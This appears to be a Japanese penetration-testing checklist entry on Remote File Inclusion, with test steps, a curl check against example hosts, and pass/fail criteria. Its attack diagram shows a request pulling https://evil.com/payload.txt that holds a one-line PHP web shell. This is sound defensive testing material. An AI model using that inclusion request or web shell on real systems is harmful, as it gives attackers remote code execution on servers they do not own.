# WA-08 RFI（Remote File Inclusion／リモートファイルインクルージョン）

## 用語

| 略語 | 正式名 | 説明 |
|------|--------|------|
| RFI | Remote File Inclusion | 外部URLのファイルを意図せず読み込ませる脆弱性 |
| LFI | Local File Inclusion | サーバ内ファイルを意図せず読み込ませる脆弱性(WA-07) |
| SSRF | Server-Side Request Forgery | サーバから任意リクエストを送信させる脆弱性(関連) |
| `allow_url_include` | PHP設定 | PHPで外部URLのincludeを許可するか制御する設定 |

## 概要

RFIは、外部URLを指定することでリモートファイルを読み込ませ、場合によってはコードとして評価させる脆弱性である。攻撃者が支配するサーバから任意コードを取得・実行させられる。RFIが成立する状況はLFIより限定的だが、影響は大きい(任意コード実行に直結)。

## 対象

- `url`、`template`、`include`、`feed`、`callback` 等でURLを指定する機能
- 外部コンテンツ取得、RSS取得、URLプレビュー、Webhook
- PHP設定で`allow_url_include=On`の環境

## 攻撃イメージ

```mermaid
sequenceDiagram
    actor Attacker as 攻撃者
    participant App as Webアプリ
    participant ExtSite as 攻撃者の外部サーバ
    Note over Attacker: 攻撃ファイルを公開<br/>https://evil.com/payload.txt
    Attacker->>App: GET /import?url=https://evil.com/payload.txt
    App->>ExtSite: HTTP GET payload.txt
    ExtSite-->>App: 攻撃コンテンツ<br/>(<?php system($_GET['c']); ?>)
    App->>App: include / 表示<br/>(コードとして評価されれば任意コード実行)
    App-->>Attacker: 攻撃コード実行結果
```

## 調査フロー

```mermaid
flowchart TD
    A[URL入力を受ける機能を抽出] --> B[許可ドメインかつ通常URLで動作確認]
    B --> C[許可ドメイン外URL投入]
    C --> D{サーバが外部にHTTP発行?}
    D -->|発行あり・内容反映| NG1[NG判定: RFI成立]
    D -->|発行のみ| NG2[NG判定: SSRF的問題]
    D -->|拒否| OK[OK判定]
```

## 調査手順

1. URL入力を受ける機能(`url`、`feed`、`callback`等)を洗い出す。
2. 許可ドメイン外のURLを指定したときの挙動を確認する。
3. 自前で用意した受信サーバ(または合意済み確認用URL)で、サーバ側からのアクセス兆候・User-Agent・送信元IPを確認する。
4. レスポンスに外部コンテンツが反映される、もしくはincludeエラーが返るか確認する。
5. 外部受信サーバを使う確認は事前合意がある場合のみ実施する。`http://`、`https://`、`ftp://`、`gopher://`等プロトコル種別も試す。

## コマンド例

```bash
# 外部URL指定試行
curl -k -x http://127.0.0.1:8080 \
  "https://example.com/import?url=https%3A%2F%2Fexample.net%2Ftest.txt" \
  -D evidence/WA-08_test_headers.txt \
  -o evidence/WA-08_test_body.txt

# 受信サーバ側でアクセスログを確認(合意済みの場合)
# tail -f /var/log/nginx/access.log | grep test.txt
```

## 判定

- OK: 許可済みURLまたは固定IDのみ受け付ける。
- NG: 任意外部URLの内容を取得、実行、表示できる。
- N/A: 外部URL読込機能がない。

## 証跡

指定URL、レスポンス、サーバ側アクセス確認結果(受信サーバログ)、エラー内容、プロトコル別の挙動を保存する。

## 関連項目

- [WA-07 LFI](./WA-07_LFI.md)
- [WA-06 ディレクトリトラバーサル](./WA-06_ディレクトリトラバーサル.md)
- [WA-13 Webコードインジェクション](./WA-13_Webコードインジェクション.md)
